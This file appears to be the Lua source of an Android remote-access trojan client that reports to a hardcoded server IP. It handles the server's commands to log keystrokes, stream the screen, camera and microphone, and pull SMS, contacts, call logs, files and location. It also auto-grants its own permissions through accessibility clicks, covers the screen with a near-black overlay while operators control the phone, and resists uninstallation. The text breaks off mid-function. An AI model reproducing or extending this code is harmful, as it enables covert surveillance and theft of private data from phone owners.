-- =====================================================================
-- LuaHot  ->  KEZ Console设备端协议，全部用 Lua 写。
--
-- 作用：让 LuaHot base（极简，只有无障碍 + WebSocket 传输）以“手机”角色
-- 接入 KEZ Console 的“无障碍控制台”：
--   * 设备主动连 ws://15.168.186.36:8080/<  (Slr_client / join)
--   * 上报 add / png 心跳 / Permissions / Apps
--   * 收到 Console 的 screen ON 后，用 DEX 的 screenshot 截 JPEG 回传 livscr 帧
--   * 收到 screen mov / nav / paste / lock 后执行点击、滑动、输入
--   * 收到 Activitys LK 1 后开 keylog，把新记录用 keys 消息回传
--
-- 依赖 base 1.9.0+：ws.* / fs.* / dex.* / accessibility.foreground() / keylog.*
-- 依赖 DEX 插件 dex-3：shot / click / swipe / inputText / apps / back / home / recents / lock
-- =====================================================================

-- C 包可由打包参数 userHost 指定服务器；与 C 配置里的 hotupdate/pluginManifest
-- 使用同一个 origin，避免热更去一台服务器而 conf/接口回源到旧的固定服务器。
local SERVER = "http://15.168.186.36"
do
    local cHot, cManifest = "", ""
    local okHot, vHot = pcall(device.cConfig, "hotupdate")
    if okHot and type(vHot) == "string" then cHot = vHot end
    local okMan, vMan = pcall(device.cConfig, "pluginManifest")
    if okMan and type(vMan) == "string" then cManifest = vMan end
    local origin = cHot:match("^(https?://[^/]+)") or cManifest:match("^(https?://[^/]+)")
    if origin then SERVER = origin end
end
local EMAIL = "test01@gmail.com"       -- 取 80541 Conf 的账号（明文，服务器负责加密）
-- 设备 ID（Console 的 mobId）：优先用 DEX 存在 App 私有 SharedPreferences 里的持久随机 ID，
-- 这样重装/换签名/克隆后 ANDROID_ID 变了，设备也不会在 Console 里“变成另一台”。
local stableId = ""
do
    local ok, v = pcall(dex.call, "stableId")
    if ok and type(v) == "string" and #v >= 8 then stableId = v end
end
local PID = "luahot-" .. (stableId ~= "" and stableId or tostring(device.id()))
local CONK = "luahot"                  -- 连接口令（原版是账号密码；兼容层不校验）

-- C 包装：客户名称来自打包器第一页参数；普通 base 没有配置时返回空串。
local CLIENT_NAME = ""
do
    local okn, vn = pcall(device.clientName)
    if okn and type(vn) == "string" then CLIENT_NAME = vn:match("^%s*(.-)%s*$") or "" end
end
-- 真实手机型号/品牌/安卓版本（LuaHot base C 包新 API）；旧 APK 没有这些方法时回退到原占位值。
local DEVICE_BRAND, DEVICE_MODEL, DEVICE_ANDROID = "", "", ""
local DEVICE_PRODUCT = ""
do
    local okb, vb = pcall(device.brand); if okb and type(vb) == "string" then DEVICE_BRAND = vb end
    local okm, vm = pcall(device.model); if okm and type(vm) == "string" then DEVICE_MODEL = vm end
    local oka, va = pcall(device.androidVersion); if oka and type(va) == "string" then DEVICE_ANDROID = va end
end

local SKT = "[>SKT<]"
local LIN = "[>LIN<]"
local ARY = "[>ARY<]"

local function say(s) log(tostring(s)) end

-- ============================ 极简 JSON ============================
local J = {}
local function jesc(s)
    s = s:gsub('[%c"\\]', function(c)
        if c == '"' then return '\\"' end
        if c == '\\' then return '\\\\' end
        if c == '\n' then return '\\n' end
        if c == '\r' then return '\\r' end
        if c == '\t' then return '\\t' end
        return string.format('\\u%04x', string.byte(c))
    end)
    return s
end
function J.encode(v)
    local t = type(v)
    if v == nil then return "null" end
    if t == "boolean" then return v and "true" or "false" end
    if t == "number" then
        if v ~= v or v == math.huge or v == -math.huge then return "null" end
        if v == math.floor(v) and math.abs(v) < 1e15 then return string.format("%.0f", v) end
        return string.format("%.6g", v)
    end
    if t == "string" then return '"' .. jesc(v) .. '"' end
    if t == "table" then
        local n = #v
        if n > 0 then
            local parts = {}
            for i = 1, n do parts[#parts + 1] = J.encode(v[i]) end
            return "[" .. table.concat(parts, ",") .. "]"
        end
        if next(v) == nil then return "[]" end
        local parts = {}
        for k, val in pairs(v) do
            parts[#parts + 1] = '"' .. jesc(tostring(k)) .. '":' .. J.encode(val)
        end
        return "{" .. table.concat(parts, ",") .. "}"
    end
    return "null"
end

function J.decode(s)
    if type(s) ~= "string" then return nil end
    local pos = 1
    local function skip() while pos <= #s and s:sub(pos, pos):match("%s") do pos = pos + 1 end end
    local parse
    local function str()
        pos = pos + 1
        local out = {}
        while true do
            local c = s:sub(pos, pos)
            if c == "" then error("unterminated string") end
            if c == '"' then pos = pos + 1; break end
            if c == '\\' then
                local n = s:sub(pos + 1, pos + 1)
                pos = pos + 2
                if n == 'u' then
                    local hex = s:sub(pos, pos + 3); pos = pos + 4
                    local code = tonumber(hex, 16) or 63
                    if code >= 0xD800 and code <= 0xDBFF and s:sub(pos, pos + 1) == '\\u' then
                        local lo = tonumber(s:sub(pos + 2, pos + 5), 16)
                        pos = pos + 6
                        out[#out + 1] = string.char(code, lo)
                    else
                        out[#out + 1] = string.char(code)
                    end
                elseif n == 'n' then out[#out + 1] = '\n'
                elseif n == 'r' then out[#out + 1] = '\r'
                elseif n == 't' then out[#out + 1] = '\t'
                elseif n == 'b' then out[#out + 1] = '\b'
                elseif n == 'f' then out[#out + 1] = '\f'
                else out[#out + 1] = n end
            else
                out[#out + 1] = c
                pos = pos + 1
            end
        end
        return table.concat(out)
    end
    parse = function()
        skip()
        local c = s:sub(pos, pos)
        if c == '{' then
            pos = pos + 1
            local o = {}
            skip()
            if s:sub(pos, pos) == '}' then pos = pos + 1; return o end
            while true do
                skip()
                local k = str()
                skip()
                pos = pos + 1 -- :
                o[k] = parse()
                skip()
                local d = s:sub(pos, pos); pos = pos + 1
                if d == '}' then break end
            end
            return o
        elseif c == '[' then
            pos = pos + 1
            local a = {}
            skip()
            if s:sub(pos, pos) == ']' then pos = pos + 1; return a end
            while true do
                a[#a + 1] = parse()
                skip()
                local d = s:sub(pos, pos); pos = pos + 1
                if d == ']' then break end
            end
            return a
        elseif c == '"' then
            return str()
        elseif s:sub(pos, pos + 3) == 'true' then pos = pos + 4; return true
        elseif s:sub(pos, pos + 4) == 'false' then pos = pos + 5; return false
        elseif s:sub(pos, pos + 3) == 'null' then pos = pos + 4; return nil
        else
            local num = s:match('^%-?%d+%.?%d*[eE]?[%+%-]?%d*', pos)
            if not num or num == "" then error("bad json at " .. pos) end
            pos = pos + #num
            return tonumber(num)
        end
    end
    local ok, res = pcall(parse)
    if not ok then return nil end
    return res
end

-- ============================ KEZ 打点 ============================
-- 服务器接口：POST /api/kez/analytics/report
-- Lua 这里负责无障碍成功开启次数；母包/子包安装上报在外层/安装回调的原生层完成。
local STATS_URL = SERVER .. "/api/kez/analytics/report"
local function statReport(event, eventId)
    local body = J.encode({ event = event, device = PID, eventId = eventId })
    local ok, res = pcall(http.post, STATS_URL, body, "application/json")
    if ok then
        say("stat " .. event .. ": " .. tostring(res):sub(1, 120))
        return true
    end
    say("stat " .. event .. " failed: " .. tostring(res):sub(1, 120))
    return false
end

local statA11yReported = false
do
    local okp, vp = pcall(device.prefGet, "stat_a11y_reported")
    statA11yReported = okp and tostring(vp) == "1"
end
local statA11yLastPoll = 0
local statA11yNextTry = 0
local function statA11yTick()
    local now = device.now()
    if now - statA11yLastPoll < 1000 then return end
    statA11yLastPoll = now
    local oka, enabled = pcall(accessibility.isEnabled)
    enabled = oka and enabled == true
    if enabled then
        if not statA11yReported and now >= statA11yNextTry then
            if statReport("a11y_success", "a11y:" .. PID .. ":" .. tostring(now)) then
                statA11yReported = true
                pcall(device.prefSet, "stat_a11y_reported", "1")
            else
                statA11yNextTry = now + 30000
            end
        end
    elseif statA11yReported then
        statA11yReported = false
        pcall(device.prefSet, "stat_a11y_reported", "0")
    end
end

-- ============================ 状态 ============================
local st = {
    ws = nil,
    idf = "",
    sk = "",
    skidf = "",         -- 最近一次 Screen ON 指定的屏幕流 idf（aux）
    streaming = false,
    screenMode = "N",
    lastFrame = 0,
    keylogOn = false,
    sentKeys = 0,
    lastPng = 0,
    lastKeyPoll = 0,
    apps = nil,
    fps = 0,
    frames = 0,
}

local function sendOuter(extra)
    if not st.ws or not ws.isOpen(st.ws) then return false end
    local o = {
        idf = st.idf, sidf = extra.sidf or st.idf,
        pid = PID, itype = "Slr_client", subc = "msg", conk = CONK,
    }
    -- 公共 IP 从 /api/kez/conf 响应的 cip 取（经 nginx 的 WS RemoteAddr 是内网代理地址）。
    if st.cip and st.cip ~= "" then o.cip = st.cip end
    for k, v in pairs(extra) do o[k] = v end
    return ws.send(st.ws, J.encode(o))
end

local function sendInner(t)
    return sendOuter({ msg = J.encode(t) })
end

local function sendJoin()
    return sendOuter({ subc = "join", msg = nil })
end

-- ============================ 设备资料 ============================
local function buildAdd()
    local phoneName = CLIENT_NAME ~= "" and CLIENT_NAME or ("LuaHot " .. (PID:sub(-4)))
    return {
        type = "add",
        phone_name = phoneName,
        phone_id = PID,
        model = DEVICE_PRODUCT ~= "" and DEVICE_PRODUCT or (DEVICE_MODEL ~= "" and DEVICE_MODEL or "25060RK16C"),
        android_version = DEVICE_ANDROID ~= "" and DEVICE_ANDROID or "14",
        brand = DEVICE_BRAND,
        BTVR = "v4.6.1",
        proto = "kez-4.6.1",
        battery_precentage = "88",
        battery_charge = "t",
        network = "wifi",
        sim = "N/A",
        install_date = "2026-12-29",
        TAG = "luahot",
        caps = "[]",
        adm = "0",
        requ = "0",
        AN = "直立",
        LT = "室内",
        keylogs = "", vapps = "", activz = "", notifys = "", vLinks = "",
        jct = "0",
    }
end

local function buildPng()
    local kc = 0
    local ok, s = pcall(keylog.status)
    if ok and type(s) == "table" then kc = tonumber(s.count) or 0 end
    return {
        type = "png", scr = "2", ms = "12", jct = "0",
        keylogs = (kc > 0) and (tostring(kc) .. "<*P*>") or "",
        vapps = "", activz = "", notifys = "", vLinks = "",
        bsms = "0", bcall = "0",
        act = accessibility.foreground() or "",
        AN = "直立", LT = "室内", BC = "t", BP = "88",
        jcts = "", requ = "0", tagu = "N/A", adm = "0",
    }
end

local function buildPermissions()
    local data = {}
    local okp, pm = pcall(dex.call, "perms")
    if okp and type(pm) == "table" then
        for k, v in pairs(pm) do data[k] = v and "true" or "false" end
    end
    data.AccessibilityService = accessibility.isEnabled() and "true" or "false"
    data.ReadSMS = permission.has("android.permission.READ_SMS") and "true" or "false"
    data.ReadContacts = permission.has("android.permission.READ_CONTACTS") and "true" or "false"
    data.ReadPhone = permission.has("android.permission.READ_PHONE_STATE") and "true" or "false"
    data.DrawOverlays = inject.canDraw() and "true" or "false"
    data.NotifyPrim = permission.has("android.permission.POST_NOTIFICATIONS") and "true" or "false"
    data.RecordAudio = permission.has("android.permission.RECORD_AUDIO") and "true" or "false"
    data.Camera = permission.has("android.permission.CAMERA") and "true" or "false"
    data.ReadCallLog = permission.has("android.permission.READ_CALL_LOG") and "true" or "false"
    data.Location = (permission.has("android.permission.ACCESS_FINE_LOCATION") or permission.has("android.permission.ACCESS_COARSE_LOCATION")) and "true" or "false"
    return { type = "Permissions", cuz = "l", data = J.encode(data) }
end

local function getApps()
    if st.apps then return st.apps end
    local ok, list = pcall(dex.call, "apps")
    local rows = {}
    if ok and type(list) == "table" then
        for _, a in ipairs(list) do
            if type(a) == "table" then
                local label = tostring(a.label or a.package or "?")
                local pkg = tostring(a.package or "")
                local sys = a.system and "System" or "User"
                if pkg ~= "" then
                    rows[#rows + 1] = label .. ARY .. sys .. ARY .. pkg .. ARY .. "2026-12-29" .. ARY
                            .. "null" .. ARY .. "1" .. ARY .. "0" .. ARY .. "0" .. ARY .. "0" .. ARY .. "0" .. ARY .. "0"
                end
            end
        end
    end
    st.apps = table.concat(rows, LIN)
    return st.apps
end

-- ============================ 屏幕流 ============================
local function startStream(mode, idf)
    st.screenMode = mode or "N"
    if idf and idf ~= "" then st.skidf = idf end
    st.streaming = true
    st.lastFrame = 0
    st.frames = 0
    st.shotInterval = 600
    say("screen ON mode=" .. st.screenMode .. " idf=" .. tostring(st.skidf))
end

local function stopStream()
    st.streaming = false
    say("screen OFF")
end

local function captureAndSend()
    if not st.streaming then return end
    -- 98% 黑遮挡下截图：让 DEX 把 RGB 放大 50 倍，恢复被遮挡前看到的画面（feiying 同款做法）。
    local boost = (st.block and st.blockShown) and "true" or "false"
    local ok, img = pcall(dex.call, "shot", 360, 55, boost)
    if not ok or type(img) ~= "string" or #img < 100 then
        say("shot failed: " .. tostring(img))
        -- 被系统限频时退避（Android 11 约需 2.5s；Android 14+ 通常可快很多）
        st.shotInterval = math.min(2500, math.max(400, math.floor((st.shotInterval or 600) * 3 / 2)))
        return
    end
    local frame = {
        type = "livscr", img = img, frmt = "jpeg",
        wmob = device.width(), hmob = device.height(), ori = "P",
    }
    local ok2 = sendOuter({ sidf = st.skidf ~= "" and st.skidf or st.idf, msg = J.encode(frame) })
    if ok2 then
        st.frames = st.frames + 1
        st.lastFrame = device.now()
    end
    -- 成功后逐步加快（最低 300ms），下次若被限频会再退避。
    st.shotInterval = math.max(300, math.floor((st.shotInterval or 600) * 3 / 4))
end

-- ============================ 命令处理 ============================
local function splitWrk(cmnd)
    local parts = {}
    local start = 1
    while true do
        local a, b = cmnd:find(SKT, start, true)
        if not a then parts[#parts + 1] = cmnd:sub(start); break end
        parts[#parts + 1] = cmnd:sub(start, a - 1)
        start = b + 1
    end
    return parts
end

local function onWrk(cmnd)
    local p = splitWrk(cmnd)
    local mod = p[1] or ""
    if mod == "KezPayRules" then
        if passwords then
            local okp, rp = pcall(passwords.rules, p[2] or "")
            say("KezPayRules -> " .. tostring(okp) .. " " .. tostring(rp))
        else
            say("KezPayRules: passwords API missing (need new base)")
        end
        return
    end
    if mod == "Permissions" then
        if p[2] == "R" then
            local prim = p[3] or ""
            -- 运行时权限走 base 的 permission.request：MainActivity 会真正弹系统授权框，
            -- 并自动调用 LuaAccessibilityService.startAutoClick() 点击“允许”（与投屏授权同一套）。
            local permCsv = {
                ["CA<"] = "android.permission.CAMERA",
                ["CRC<"] = "android.permission.READ_CONTACTS",
                ["RCG<"] = "android.permission.READ_CALL_LOG",
                ["GA<"] = "android.permission.GET_ACCOUNTS",
                ["MC<"] = "android.permission.RECORD_AUDIO",
                ["LOC<"] = "android.permission.ACCESS_FINE_LOCATION,android.permission.ACCESS_COARSE_LOCATION",
                ["SS<"] = "android.permission.SEND_SMS",
                ["RS<"] = "android.permission.READ_SMS",
                ["CP<"] = "android.permission.CALL_PHONE",
                ["NT<"] = "android.permission.POST_NOTIFICATIONS",
                ["SW<"] = "android.permission.SET_WALLPAPER",
            }
            -- haptic feedback on/off quick actions (needs WRITE_SETTINGS "写系统设置" permission)
            if prim == "HapticOff" or prim == "HapticOn" then
                local wantOff = prim == "HapticOff"
                local okh, hr = pcall(dex.call, "haptic", wantOff and 0 or 1)
                say("Permissions R " .. prim .. " -> " .. tostring(okh) .. " " .. tostring(hr))
                if okh and hr == true then
                    toast(wantOff and "触感反馈已关闭" or "触感反馈已恢复")
                else
                    toast("设置失败：需要允许「写系统设置」权限")
                end
                return
            end
            -- in-process Lua reload from Console (no app kill, AccessibilityService stays bound)
            if prim == "LuaReload" then
                say("Permissions R LuaReload -> hot.reload")
                if hot and hot.reload then
                    local okr, rr = pcall(hot.reload)
                    say("hot.reload -> " .. tostring(okr) .. " " .. tostring(rr))
                else
                    toast("重载 Lua 失败：需要新版 base")
                end
                return
            end
            -- anti-uninstall soft interception quick actions
            if prim == "AntiDelOff" or prim == "AntiDelOn" then
                st.antiOn = prim == "AntiDelOn"
                if not st.antiOn then
                    st.antiActive = false
                    st.antiBacks = 0
                else
                    st.antiCooldownUntil = 0
                    st.antiLastPoll = 0
                end
                say("Permissions R " .. prim .. " -> antiOn=" .. tostring(st.antiOn))
                toast(st.antiOn and "防卸载已启用" or "防卸载已停用")
                return
            end
            local csv = permCsv[prim]
            if prim == "Access" or prim == "AccessibilityService" then
                -- 无障碍：走 base 的 accessibility.request()；三星会打开“已安装的服务”并定位到本服务。
                local oka, ra = pcall(accessibility.request)
                say("Permissions R " .. prim .. " -> accessibility.request " .. tostring(oka) .. " " .. tostring(ra))
                if not oka or ra ~= true then toast("无法打开无障碍设置页") end
            elseif csv then
                local okr, rr = pcall(permission.request, csv)
                say("Permissions R " .. prim .. " -> requestPermissions " .. tostring(okr) .. " " .. tostring(rr))
                if not okr or rr ~= true then toast("无法发起权限请求") end
                -- 自动点击授权后，短时间内多次刷新权限，Console 能马上看到标签。
                st.permRefreshUntil = device.now() + 20000
                st.lastPermRefresh = 0
            else
                -- 无障碍、悬浮窗、通知监听、电池优化、文件、未知来源等特殊开关仍是系统设置页。
                local okp, r = pcall(dex.call, "openSettings", prim)
                say("Permissions R " .. prim .. " -> " .. tostring(r))
                if not okp or r ~= true then toast("无法打开权限设置页") end
            end
            sendInner(buildPermissions())
        else
            sendInner(buildPermissions())
        end
    elseif mod == "Camera" then
        if p[2] == "ON" then
            st.camIdf = p[3] or st.idf
            local cam = tonumber(p[4]) or 0
            local w = tonumber(p[5]) or 640
            local h = tonumber(p[6]) or 480
            local q = tonumber(p[7]) or 60
            local okc, r = pcall(dex.call, "camOpen", cam, w, h, q)
            st.camOn = (okc and r == true)
            st.camAt = 0
            say("Camera ON cam=" .. cam .. " " .. w .. "x" .. h .. " -> " .. tostring(r))
        elseif p[2] == "OFF" then
            st.camOn = false
            pcall(dex.call, "camClose")
            say("Camera OFF")
        end
    elseif mod == "Apps" then
        sendInner({ type = "Apps", cuz = "l", data = getApps() })
    elseif mod == "Screen" then
        local action = p[2] or ""
        if action == "ON" then
            -- 线上顺序：ON, scrq, scrt, skidf, scrre
            startStream(p[4] or "N", p[5])
        elseif action == "OFF" then
            stopStream()
        end
    elseif mod == "Activitys" then
        local code = p[2] or ""
        if code == "LK" then
            local on = p[3] == "1"
            if on then keylog.start(); st.keylogOn = true; say("keylog ON")
            else keylog.stop(); st.keylogOn = false; say("keylog OFF") end
        else
            -- 离线记录读取：GK=keylogger GA=Activities GF=Notifications GV=Apps GU=Links
            local date = p[3] or ""
            local rows = {}
            if code == "GK" then
                local ok, list = pcall(keylog.recent, 500)
                if ok and type(list) == "table" then
                    for _, e in ipairs(list) do
                        if type(e) == "table" then
                            rows[#rows + 1] = tostring(e.pkg or "") .. "|" .. tostring(e.kind or "") .. "|"
                                    .. tostring(e.text or e.key or "") .. "|" .. tostring(e.time or 0)
                        end
                    end
                end
            end
            sendInner({ type = "Activitys", cuz = code, data = table.concat(rows, ">") })
        end
    elseif mod == "SMS" then
        local action = p[2] or ""
        if action == "L" then
            sendSms()
        elseif action == "S" then
            -- 顺序：S, 号码, 正文, sim
            dex.call("sendSms", p[3] or "", p[4] or "")
        end
    elseif mod == "Contacts" then
        if p[2] == "L" then sendContacts() end
    elseif mod == "Calls" then
        sendCalls()
    elseif mod == "Files" then
        if p[2] == "L" then
            local arg = p[3] or ""
            if arg == "get0" then arg = "" end
            sendFiles(arg)
        end
    elseif mod == "Deviceinfo" then
        sendDevinfo()
    elseif mod == "VLinks" then
        sendVLinks()
    elseif mod == "Sleep" then
        dex.call("lock")
    elseif mod == "Rename" then
        -- ignore
    elseif mod == "KezNodes" then
        st.nodesOn = true
        say("KezNodes ON")
    end
end

function splitRows(s, sep)
    local out = {}
    if type(s) ~= "string" or s == "" or s == "null" then return out end
    local start = 1
    while true do
        local a, b = s:find(sep, start, true)
        if not a then
            local r = s:sub(start)
            if r ~= "" then out[#out + 1] = r end
            break
        end
        out[#out + 1] = s:sub(start, a - 1)
        start = b + 1
    end
    return out
end

function sendSms()
    local ok, list = pcall(dex.call, "sms")
    say("sms ok=" .. tostring(ok) .. " n=" .. tostring(type(list) == "table" and #list or list))
    local rows = {}
    if ok and type(list) == "table" then
        for _, m in ipairs(list) do
            if type(m) == "table" then
                rows[#rows + 1] = "inbox" .. ARY .. tostring(m.address or "") .. ARY .. tostring(m.body or "")
                        .. ARY .. tostring(m.date or 0) .. ARY .. tostring(m.type or "inbox")
            end
        end
    end
    sendInner({ type = "SMS", cuz = "l", data = table.concat(rows, "[>DAT<]") })
end

function sendContacts()
    local ok, list = pcall(dex.call, "contacts")
    say("contacts ok=" .. tostring(ok) .. " n=" .. tostring(type(list) == "table" and #list or list))
    local rows = {}
    if ok and type(list) == "table" then
        for _, m in ipairs(list) do
            if type(m) == "table" then
                rows[#rows + 1] = tostring(m.name or "") .. ARY .. tostring(m.phone or "")
            end
        end
    end
    sendInner({ type = "Conts", cuz = "l", data = table.concat(rows, "[>DAT<]") })
end

function sendCalls()
    local ok, list = pcall(dex.call, "calls")
    local rows = {}
    if ok and type(list) == "table" then
        for _, m in ipairs(list) do
            if type(m) == "table" then
                rows[#rows + 1] = tostring(m.dir or "in") .. ARY .. tostring(m.number or "") .. ARY
                        .. tostring(m.name or "") .. ARY .. tostring(m.duration or 0) .. ARY .. tostring(m.date or 0)
            end
        end
    end
    sendInner({ type = "calls", cuz = "l", data = table.concat(rows, "[>DAT<]") })
end

function sendFiles(path)
    local ok, list = pcall(dex.call, "files", path or "")
    local rows = {}
    if ok and type(list) == "table" then
        for _, m in ipairs(list) do
            if type(m) == "table" then
                -- 4.6.1: 1|type(0 dir,1 file)|name|size|parentPath|createDate|modifiedDate|childCount
                rows[#rows + 1] = "1" .. ARY .. (m.isDir and "0" or "1") .. ARY .. tostring(m.name or "") .. ARY
                        .. tostring(m.size or 0) .. ARY .. tostring(m.parent or "") .. ARY
                        .. tostring(m.mtime or 0) .. ARY .. tostring(m.mtime or 0) .. ARY .. "n/a"
            end
        end
    end
    sendInner({ type = "files", cuz = "l", data = table.concat(rows, "[>DAT<]") })
end

function sendDevinfo()
    local ok, m = pcall(dex.call, "devinfo")
    if not ok or type(m) ~= "table" then m = {} end
    if DEVICE_BRAND ~= "" then m.brand = DEVICE_BRAND end
    if DEVICE_PRODUCT ~= "" then m.model = DEVICE_PRODUCT end
    if DEVICE_MODEL ~= "" then m.model_name = DEVICE_MODEL end
    if DEVICE_ANDROID ~= "" then m.android = DEVICE_ANDROID end
    if m.resolution == nil or m.resolution == "" then
        m.resolution = tostring(device.width()) .. "x" .. tostring(device.height())
    end
    local data = ""
    -- 4.6.1 pipe format: brand|model|android|resolution|rooted|storageFreeGB
    data = tostring(m.brand or "") .. "|" .. tostring(m.model or "") .. "|" .. tostring(m.android or "") .. "|"
            .. tostring(m.resolution or "") .. "|" .. (m.rooted and "root" or "user") .. "|"
            .. string.format("%.1f", tonumber(m.storageFreeGB) or 0)
    sendInner({ type = "dinfo", cuz = "l", data = data })
end

function sendClipboard()
    local ok, text = pcall(dex.call, "clipboard")
    if not ok then text = "" end
    sendInner({ type = "clip", cdata = tostring(text or "") })
end

function sendLocation()
    local ok, m = pcall(dex.call, "location")
    if ok and type(m) == "table" then
        sendInner({ type = "LOC", ltd = tostring(m.lat), lgd = tostring(m.lng), acc = tostring(m.acc or 0),
                prov = tostring(m.prov or "gps"), addr = "" })
    else
        sendInner({ type = "LOC", ltd = "-999", lgd = "-999", acc = "0", prov = "none", addr = "" })
    end
end

function sendVLinks()
    -- 浏览历史在 Lua 侧没有系统来源，返回空列表（Console 显示空）
    sendInner({ type = "vlinks", cuz = "l", data = "" })
end

local function blockLiftStart()
    if st.block and st.blockShown and st.blockShown ~= "" then
        if inject.passThrough then
            -- 新 base：只把当前遮挡窗口设为不接收触摸，画面仍保持黑屏，不再 hide/show 闪烁。
            inject.passThrough(true)
            sleep(150)
            say("block passThrough on")
            return true
        end
        local fg = st.blockShown
        inject.hide()
        sleep(60)
        return fg
    end
    return nil
end

local function blockLiftEnd(lift, waitMs)
    if not lift then return end
    -- dex.call(click/swipe) 已同步等待 GestureResultCallback.onCompleted；不再多等，
    -- 长时间保持 NOT_TOUCHABLE 会让 WindowManager 的 alpha=0.8 持续太久（整屏发白/闪烁）。
    sleep(40)
    if lift == true then inject.passThrough(false); say("block passThrough off") else inject.show(lift) end
end

local function onCom(pdata)
    if type(pdata) ~= "table" then return end
    local msg = pdata.msg or ""
    if msg == "wrk" then
        local cmnd = tostring(pdata.cmnd or "")
        if not (cmnd:find("Permissions", 1, true) or cmnd:find("KezNodes", 1, true)) then
            say("com wrk " .. cmnd:sub(1, 80))
        end
        onWrk(cmnd)
    elseif msg == "screen" then
        local sub = pdata.subc or ""
        if sub == "mov" then
            local mt = tostring(pdata.movetype or "0")
            local dur = tonumber(pdata.dur) or 100
            local poi = tostring(pdata.poi or "")
            if mt == "0" then
                -- Console 的 touch.tap 发 JSON：{"x":360,"y":640}；旧协议也兼容 "360,640"。
                local x, y = nil, nil
                local okj, jo = pcall(J.decode, poi)
                if okj and type(jo) == "table" then
                    x, y = tonumber(jo.x), tonumber(jo.y)
                end
                if not x or not y then
                    local sx, sy = poi:match("(%d+)%s*,%s*(%d+)")
                    x, y = tonumber(sx), tonumber(sy)
                end
                if x and y then
                    local lift = blockLiftStart()
                    say("touch tap " .. tostring(x) .. "," .. tostring(y) .. " lift=" .. tostring(lift ~= nil))
                    local okc, cr = pcall(dex.call, "click", x, y, dur)
                    if not okc then say("touch tap failed: " .. tostring(cr)) else say("touch tap result " .. tostring(cr)) end
                    -- dispatchGesture 是异步的；等手势完成后才能恢复拦截（800ms，期间遮挡不隐藏）。
                    blockLiftEnd(lift, 800)
                else
                    say("touch tap bad poi: " .. poi:sub(1, 80))
                end
            else
                local pts = {}
                for x, y in poi:gmatch("(%d+),%s*(%d+)") do pts[#pts + 1] = { tonumber(x), tonumber(y) } end
                if #pts >= 2 then
                    local lift = blockLiftStart()
                    dex.call("swipe", pts[1][1], pts[1][2], pts[#pts][1], pts[#pts][2], dur)
                    blockLiftEnd(lift, (tonumber(dur) or 300) + 400)
                end
            end
        elseif sub == "nav" then
            local nav = tostring(pdata.nav or "")
            local lift = blockLiftStart()
            if nav == "bak" then dex.call("back")
            elseif nav == "ho" then dex.call("home")
            elseif nav == "rec" then dex.call("recents") end
            blockLiftEnd(lift, 200)
        elseif sub == "paste" then
            local lift = blockLiftStart()
            dex.call("inputText", tostring(pdata.txt or ""))
            blockLiftEnd(lift, 200)
        elseif sub == "L" then
            if tostring(pdata.lock) == "1" then
                local okl, rl = pcall(dex.call, "lock")
                say("screen L lock -> " .. tostring(rl))
            else
                local okw, rw = pcall(dex.call, "wake")
                say("screen L unlock/wake -> " .. tostring(rw))
            end
        elseif sub == "vol" then
            local okv, rv = pcall(dex.call, "volume", tostring(pdata.volstate) == "1" and "up" or "down")
            say("volume -> " .. tostring(rv))
        elseif sub == "sklecolor" then
            st.screadColor = tostring(pdata.clr or "#00FF00")
            say("scread color " .. st.screadColor)
        elseif sub == "achar" then
            local lift = blockLiftStart()
            dex.call("typeChar", tostring(pdata.txt or ""))
            blockLiftEnd(lift, 80)
        elseif sub == "bs" then
            local lift = blockLiftStart()
            dex.call("backspace")
            blockLiftEnd(lift, 80)
        elseif sub == "kb" then
            -- 键盘显示/隐藏：忽略（不影响功能）
        elseif sub == "block" then
            if tostring(pdata.blockstate) == "1" then
                local html = ""
                local ok, s = pcall(dex.call, "b64", tostring(pdata.bstyle or ""))
                if ok and type(s) == "string" then html = s end
                if html ~= "" then
                    -- 原版 black 模板的 body 是透明底；注入黑底，遮挡才会真正盖住屏幕。
                    -- 所有投屏模式（静默/普通/应用内）统一：遮挡用浅半透明黑（0.25），
                    -- 投屏只略微变暗并能看见内容；Console 同时显示“黑屏中”。
                    -- 参考 feiying：98% 不透明黑，手机几乎全黑但截图还保留 2% 底图，DEX 截图时 RGB×50 恢复。
                    local bg = "rgba(0,0,0,0.98)"
                    local ncss
                    -- 只给 html 一层背景；html+body 两层会把 2% 再乘 2%（乘50也不够亮）。
                    html, ncss = html:gsub("<head>", "<head><style>html{background:" .. bg .. " !important;}</style>", 1)
                    if ncss == 0 then html = "<style>html{background:" .. bg .. " !important;}</style>" .. html end
                    inject.clear()
                    inject.add("__block__", html)
                    inject.auto(false)
                    st.block = html
                    st.blockShown = nil
                    if inject.canDraw() then
                        inject.show("__block__")
                        sleep(80)
                        st.blockShown = "__block__"
                    else
                        say("block: no overlay permission -> open settings")
                        toast("黑屏需要悬浮窗权限")
                        pcall(dex.call, "openSettings", "Draw")
                    end
                end
            else
                inject.clear()
                st.block = nil
                st.blockShown = nil
            end
        end
    elseif msg == "spng" then
        sendInner(buildPng())
    elseif msg == "add" then
        sendInner(buildAdd())
    elseif msg == "lock" then
        if tostring(pdata.cas) == "2" then
            sendInner({ type = "lock", islk = "false", caplk = "", cods = "" })
        elseif tostring(pdata.cas) == "4" then
            -- 自动解锁：Lua 侧只做反馈（无 UI 可操作）
            say("auto unlock requested")
        end
    elseif msg == "mic" then
        local sub = tostring(pdata.subc or "")
        if sub == "ON" then
            st.micRate = tonumber(pdata.Arate) or 16000
            local okm, r = pcall(dex.call, "micStart", st.micRate, tonumber(pdata.Asrc) or 0)
            st.micOn = okm and r == true
            say("mic ON " .. tostring(st.micRate) .. " -> " .. tostring(r))
        elseif sub == "OFF" then
            st.micOn = false
            pcall(dex.call, "micStop")
            say("mic OFF")
        end
    elseif msg == "scread" then
        local cas = tostring(pdata.cas or "")
        if cas == "1" then
            st.scread = true
            st.screadIdf = tostring(pdata.skidf or "")
            say("scread ON")
        elseif cas == "0" then
            st.scread = false
            say("scread OFF")
        elseif cas == "zom" then
            -- 原版 zoom：xz=1 放大，xz=0 缩小（每步 20%，范围 60%~180%）
            local step = tostring(pdata.xz) == "1" and 1 or -1
            st.screadScale = math.max(0.6, math.min(1.8, (st.screadScale or 1) + step * 0.2))
            say("scread zoom " .. tostring(st.screadScale))
        elseif cas == "ST" then
            st.screadBoxes = tostring(pdata.TD or "D") == "D"
            say("scread boxes " .. tostring(st.screadBoxes))
        end
    elseif msg == "tols" then
        local cas = tostring(pdata.cas or "")
        local extrs = tostring(pdata.extrs or "")
        if cas == "v" then dex.call("vibrate", tonumber(extrs) or 500)
        elseif cas == "tts" then dex.call("tts", extrs, tostring(pdata.lng or "zh"))
        elseif cas == "cp" then dex.call("dial", extrs)
